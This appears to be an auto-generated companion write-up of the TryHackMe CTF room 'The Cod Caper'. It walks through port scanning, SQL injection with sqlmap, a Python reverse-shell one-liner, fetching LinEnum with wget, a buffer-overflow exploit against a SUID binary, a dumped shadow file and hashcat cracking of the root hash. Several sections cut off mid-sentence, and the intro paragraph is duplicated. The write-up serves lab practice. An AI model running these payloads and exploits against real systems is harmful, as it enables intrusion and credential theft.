# The Cod Caper

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B4CB088882DC28D0`
> Repository: jesusgavancho/TryHackMe_and_HackTheBox
> Original path: The Cod Caper.md
> Source: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/The%20Cod%20Caper.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Hello there my name is Pingu. I've come here to put in a request to get my fish back! My dad recently banned me from eating fish, as I wasn't eating my vegetables. He locked all the fish in a chest, and hid the key on my old pc, that he recently repurposed into a server. As all penguins are natural experts in penetration testing, I figured I could get the key myself! Unfortunately he banned every IP from Antarctica, so I am unable to do anything to the server. Therefore I call upon you my dear ally to help me get my fish back! Naturally I'll be guiding you through the process. Note: This room expects some basic pen testing knowledge, as I will not be going over every tool in detail that is u

## Concept

Hello there my name is Pingu. I've come here to put in a request to get my fish back! My dad recently banned me from eating fish, as I wasn't eating my vegetables. He locked all the fish in a chest, and hid the key on my old pc, that he recently repurposed into a server. As all penguins are natural experts in penetration testing, I figured I could get the key myself! Unfortunately he banned every IP from Antarctica, so I am unable to do anything to the server. Therefore I call upon you my dear ally to help me get my fish back! Naturally I'll be guiding you through the process. Note: This room expects some basic pen testing knowledge, as I will not be going over every tool in detail that is u

## Objective

Reproduce the documented solution for The Cod Caper and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Host Enumeration
- Web Enumeration
- Web Exploitation
- Command Execution

## Tools

nmap, gobuster, dirb, sqlmap, wget, netcat, python, pwntools, gdb, file, hashcat, ltrace

## Phases

### enumeration: Host Enumeration

The first step is to see what ports and services are running on the target machine. Recommended Tool - nmap: Useful flags: p Used to specify which port to analyze, can also be used to specify a range of ports i.e -p 1-1000 sC Runs default scripts on the port, useful for doing basic analysis on the service running on a port A Aggressive mode, go all out and try to get as much information as possible Answer the questions below How many ports are open on the target machine? 2* What is the http-titl

**Expected:** ┌──(kali㉿kali)-[~]
└─$ rustscan -a {target_ip} --ulimit 5500 -b 65535 -- -A
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
Real hackers hack time ⌛

[~] The config file is expected to be at "/home/kali/.rustscan.toml"
[~] Automatically increasing ulimit value to 5500.
[!] File limit is lower than default batch size. Consider upping with --ulimit. May cause harm to sensitive servers
Open {target_ip}:22
Open {target_ip}:80
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

[~] Starting Nmap 7.93 ( https://nmap.org ) at 2022-12-26 20:50 EST
NSE: Loaded 155 scripts for scanning.
NSE: Scr

### enumeration: Web Enumeration

Since the only services running are SSH and Apache, it is safe to assume that we should check out the web server first for possible vulnerabilities. One of the first things to do is to see what pages are available to access on the web server. Recommended tool: gobuster Useful flags: x Used to specify file extensions i.e "php,txt,html" url Used to specify which url to enumerate wordlist Used to specify which wordlist that is appended on the url path i.e "http://url.com/word1" "http://url.com/word

**Expected:** ┌──(kali㉿kali)-[~]
└─$ gobuster dir -u http://{target_ip}/ -w /usr/share/wordlists/dirb/common.txt -t 64 -k -x txt,php,py,html
===============================================================
Gobuster v3.3
by OJ Reeves (@TheColonial) & Christian Mehlmauer (@firefart)
===============================================================
[+] Url:                     http://{target_ip}/
[+] Method:                  GET
[+] Threads:                 64
[+] Wordlist:                /usr/share/wordlists/dirb/common.txt
[+] Negative Status codes:   404
[+] User Agent:              gobuster/3.3
[+] Extensions:              txt,php,py,html
[+] Timeout:                 10s
===============================================================
2022/12/26 20:56:34 Starting gobuster in directory enumeration mode
===============================================================
/.htpasswd.php        (Status: 403) [Size: 278]
/.html                (Status: 403) [Size: 278]
/.htpasswd.py         (Status: 403) [Siz

### exploitation: Web Exploitation

The admin page seems to give us a login form. In situations like this it is always worth it to check for "low-hanging fruit". In the case of login forms one of the first things to check for is SQL Injection. Recommended Tool: sqlmap Useful Flags: u Specifies which url to attack forms Automatically selects parameters from elements on the page dump Used to retrieve data from the db once SQLI is found a Grabs just about everything from the db Answer the questions below What is the admin username? I

**Expected:** https://www.aldeid.com/wiki/Sqlmap

sqli

entering ' in form

You have an error in your SQL syntax; check the manual that corresponds to your MySQL server version for the right syntax to use near ''''' at line 1 (vulnerable to sqli)

using sqlmap

┌──(kali㉿kali)-[~]
└─$ sqlmap -u http://{target_ip}/administrator.php --forms --dump
        ___
       __H__                                                                                                  
 ___ ___[.]_____ ___ ___  {1.6.12#stable}                                                                     
|_ -| . [.]     | .'| . |                                                                                     
|___|_  [)]_|_|_|__,|  _|                                                                                     
      |_|V...       |_|   https://sqlmap.org                                                                  

[!] legal disclaimer: Usage of sqlmap for attacking targets without prior mutual consent is illeg

### analysis: Command Execution

It seems we have gained the ability to run commands! Since this is my old PC, I should still have a user account! Let's run a few test commands, and then try to gain access! Method 1: nc Reverse shell: This machine has been outfitted with nc, a tool that allows you to make and receive connections and send data. It is one of the most popular tools to get a reverse shell. Some great places to find reverse shell payloads are highoncoffee and Pentestmonkey After this you will have to do some additio

**Expected:** after login

http://{target_ip}/2591c98b70119fe624898b1e424b5e91.php

revshell

https://highon.coffee/blog/reverse-shell-cheat-sheet/

python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{target_ip}",1337));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'

┌──(kali㉿kali)-[~]
└─$ rlwrap nc -lnvp 1337
Ncat: Version 7.93 ( https://nmap.org/ncat )
Ncat: Listening on :::1337
Ncat: Listening on 0.0.0.0:1337
Ncat: Connection from {target_ip}.
Ncat: Connection from {target_ip}:37076.
/bin/sh: 0: can't access tty; job control turned off

┌──(kali㉿kali)-[~]
└─$ rlwrap nc -lnvp 1337
Ncat: Version 7.93 ( https://nmap.org/ncat )
Ncat: Listening on :::1337
Ncat: Listening on 0.0.0.0:1337
Ncat: Connection from {target_ip}.
Ncat: Connection from {target_ip}:37076.
/bin/sh: 0: can't access tty; job control turned off
$ export TERM=xterm
$ export SHELL=bash
$ which python3
/usr/bin/pytho

### enumeration: LinEnum

LinEnum is a bash script that searches for possible ways to priv esc. It is incredibly popular due to the sheer amount of possible methods that it checks for, and often times Linenum is one of the first things to try when you get shell access. Methods to get Linenum on the system Method 1: SCP Since you have ssh access on the machine you can use SCP to copy files over. In the case of Linenum you would run scp {path to linenum} {user}@{host}:{path}. Example: scp /opt/LinEnum.sh pingu@{target_ip}:

**Expected:** ┌──(kali㉿kali)-[~]
└─$ locate LinEnum
/home/kali/Downloads/LinEnum.sh
                                                                                                              
┌──(kali㉿kali)-[~]
└─$ cd /home/kali/Downloads
                                                                                                              
┌──(kali㉿kali)-[~/Downloads]
└─$ python3 -m http.server 80
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...

pingu@ubuntu:~$ cd /tmp
pingu@ubuntu:/tmp$ ls
p  systemd-private-8858506f7bd24cd1a414a769c3dfc612-systemd-timesyncd.service-oolTiU  VMwareDnD
pingu@ubuntu:/tmp$ wget http://{target_ip}:80/LinEnum.sh
--2022-12-26 19:30:09--  http://{target_ip}/LinEnum.sh
Connecting to {target_ip}:80... connected.
HTTP request sent, awaiting response... 200 OK
Length: 46631 (46K) [text/x-sh]
Saving to: ‘LinEnum.sh’

LinEnum.sh                  100%[=========================================>]  45.54K  68.7KB/s    in 0.7s    

2022-12-26 19:30:10 (68.7 KB/s)

### analysis: pwndbg

Luckily for us I was able to snag a copy of the source code from my dad's flash drive The SUID file seems to expect 32 characters of input, and then immediately exits. This seems to warrant further investigation. Luckily I was practicing binary exploitation back when I was using that PC, so I have tools preinstalled to examine. One of those tools is pwndbg, a plugin for GDB which allows you to better examine binary files. Run gdb /opt/secret/root and you should see a screen similar to this This

```text
#include "unistd.h" #include "stdio.h" #include "stdlib.h" void shell(){ setuid(1000); setgid(1000); system("cat /var/backups/shadow.bak"); } void get_input(){ char buffer[32]; scanf("%s",buffer); } int main(){ get_input(); }
  

Este código es un programa escrito en lenguaje C que incluye tres funciones: "shell", "get_input" y "main".

La función "shell" utiliza las funciones "setuid" y "setgid" para establecer el ID de usuario y el ID de grupo del proceso en 1000. Luego utiliza la función "system" para ejecutar el comando "cat /var/backups/shadow.bak", que muestra el contenido del archivo "shadow.bak" en el directorio "/var/backups".

La función "get_input" declara una variable de tipo char llamada "buffer" con un tamaño de 32 bytes y luego utiliza la función "scanf" para leer una cadena de caracteres desde la entrada estándar y almacenarla en "buffer".

La función "main" es la función principal del programa y llama a la función "get_input" para leer la entrada del usuario.

En resumen, este programa lee una cadena de caracteres de la entrada estándar y luego muestra el contenido del archivo "shadow.bak" en el directorio "/var/backups". Es importante tener en cuenta que este programa también establece el ID de usuario y el ID de grupo del proceso en 1000, lo que significa que el programa se ejecutará con los permisos del usuario y el grupo con IDs 1000. Si este programa se ejecuta como root, podría tener acceso a archivos y directorios restringidos y puede representar un riesgo de seguridad.
```

**Expected:** pingu@ubuntu:/opt/secret$ file root
root: setuid ELF 32-bit LSB executable, Intel 80386, version 1 (SYSV), dynamically linked, interpreter /lib/ld-linux.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=af41c72a4c8f1a4d720315cdafa47536e92657b2, not stripped

In byte architectures, **little-endian** is also known as LSB, referring to the Least Significant Byte coming first.

I'll do my way :)

pingu@ubuntu:/opt/secret$ python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 ...
{target_ip} - - [27/Dec/2022 07:22:39] "GET /root HTTP/1.1" 200 -

┌──(kali㉿kali)-[~/bufferoverflow/penguin]
└─$ wget http://{target_ip}:8000/root
--2022-12-27 10:22:40--  http://{target_ip}:8000/root
Connecting to {target_ip}:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 7516 (7.3K) [application/octet-stream]
Saving to: ‘root’

root                        100%[=========================================>]   7.34K  --.-KB/s    in 0s      

2022-12-27 10:22:40 (182 MB/s) - ‘root’ saved [7516/751

### exploitation: Binary-Exploitaion: Manually

Previously we figured out that we need to provide 44 characters of input, and then we can execute whatever part of the program we want. Now the next step is to find out exactly where the shell function is in memory so we know what to set EIP to. GDB supports this as well with the disassemble command. Type disassemble shell, and this should pop up. What we're interested in is the hex memory addresses. So from what we know all we have to do is provide 44 characters, and then "0x080484cb" and the s

**Expected:** I'd already dit it :)

but second method is new for me

┌──(kali㉿kali)-[~/bufferoverflow/penguin]
└─$ python2 -c 'import struct;print "A"*44 + struct.pack("<I",0x080484cb)' | ./root
cat: /var/backups/shadow.bak: No such file or directory
zsh: done                python2 -c 'import struct;print "A"*44 + struct.pack("<I",0x080484cb)' | 
zsh: segmentation fault  ./root

pingu@ubuntu:/opt/secret$ python2 -c 'import struct;print "A"*44 + struct.pack("<I",0x080484cb)' | ./root
root:$6$rFK4s/vE$zkh2/RBiRZ746OW3/Q/zqTRVfrfYJfFjFc2/q.oYtoF1KglS3YWoExtT3cvA3ml9UtDS8PFzCk902AsWx00Ck.:18277:0:99999:7:::
daemon:*:17953:0:99999:7:::
bin:*:17953:0:99999:7:::
sys:*:17953:0:99999:7:::
sync:*:17953:0:99999:7:::
games:*:17953:0:99999:7:::
man:*:17953:0:99999:7:::
lp:*:17953:0:99999:7:::
mail:*:17953:0:99999:7:::
news:*:17953:0:99999:7:::
uucp:*:17953:0:99999:7:::
proxy:*:17953:0:99999:7:::
www-data:*:17953:0:99999:7:::
backup:*:17953:0:99999:7:::
list:*:17953:0:99999:7:::
irc:*:17953:0:99999:7:::
gnats:*

### exploitation: Binary Exploitation: The pwntools way

Pwntools is a python library dedicated to making everything we just did in the last task much simpler. However, since it is a library, it requires python knowledge to use to it's full potential, and as such everything in this task will be done using a python script. We start off the script with: from pwn import * proc = process('/opt/secret/root') This imports all the utilities from the pwntools library so we can use them in our script, and then creates a process that we can interact with using

**Expected:** ┌──(kali㉿kali)-[/tmp]
└─$ python pwn.py 
Traceback (most recent call last):
  File "/tmp/pwn.py", line 1, in 
    from pwn import *
  File "/tmp/pwn.py", line 2, in 
    proc = process('/home/kali/bufferoverflow/penguin/root')
NameError: name 'process' is not defined

┌──(kali㉿kali)-[/tmp]
└─$ cat b.py   
from pwn import *
proc = process('/home/kali/bufferoverflow/penguin/root')
elf = ELF('/home/kali/bufferoverflow/penguin/root')
shell_func = elf.symbols.shell
payload = fit({
44: shell_func # this adds the value of shell_func after 44 characters
})
proc.sendline(payload)
proc.interactive()

┌──(kali㉿kali)-[/tmp]
└─$ python b.py  
[+] Starting local process '/home/kali/bufferoverflow/penguin/root': pid 481464
[*] '/home/kali/bufferoverflow/penguin/root'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x8048000)
    RWX:      Has RWX segments
[*] Switching to interactive mode
cat: /var/

### analysis: Finishing the job

Now that we have the password hashes, we can crack them and get the root password! Recall from the previous outputs that our root password hash is "$6$rFK4s/vE$zkh2/RBiRZ746OW3/Q/zqTRVfrfYJfFjFc2/q.oYtoF1KglS3YWoExtT3cvA3ml9UtDS8PFzCk902AsWx00Ck.". Luckily hashcat supports cracking linux password hashes. You can find a list of hashcat modes here and rockyou.txt(a popular wordlist) here (if you don't already have it on your system) Recommended tool - Hashcat: Usage: hashcat {flags} {hashfile} {wo

Documented artifact:
https://hashcat.net/wiki/doku.php?id=example_hashes

-m 1800

sha512crypt $6$, SHA512 (Unix) 2

┌──(kali㉿kali)-[~/bufferoverflow/penguin]
└─$ cat penguin.hash                    
$6$rFK4s/vE$zkh2/RBiRZ746OW3/Q/zqTRVfrfYJfFjFc2/q.oYtoF1KglS3YWoExtT3cvA3ml9UtDS8PFzCk902AsWx00Ck.

┌──(kali㉿kali)-[~/bufferoverflow/penguin]
└─$ hashcat -m 1800 -a 0 penguin.hash /usr/share/wordlists/rockyou.txt                         
hashcat (v6.2.6) starting

OpenCL API (OpenCL 3.0 PoCL 3.0+debian  Linux, None+Asserts, RELOC, LLVM 14.0.6, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
============================================================================================================================================
* Device #1: pthread-Intel(R) Core(TM) i5-10210U CPU @ 1.60GHz, 1240/2545 MB (512 MB allocatable), 4MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique sal

**Expected:** outputs that our root password hash is "$6$rFK4s/vE$zkh2/RBiRZ746OW3/Q/zqTRVfrfYJfFjFc2/q.

## Source

- Repository: `jesusgavancho/TryHackMe_and_HackTheBox`
- Path: `The Cod Caper.md`
- Commit: `79a1966038832fba66dd39cfa0d8a08622530192`
- URL: https://github.com/jesusgavancho/TryHackMe_and_HackTheBox/blob/79a1966038832fba66dd39cfa0d8a08622530192/The%20Cod%20Caper.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
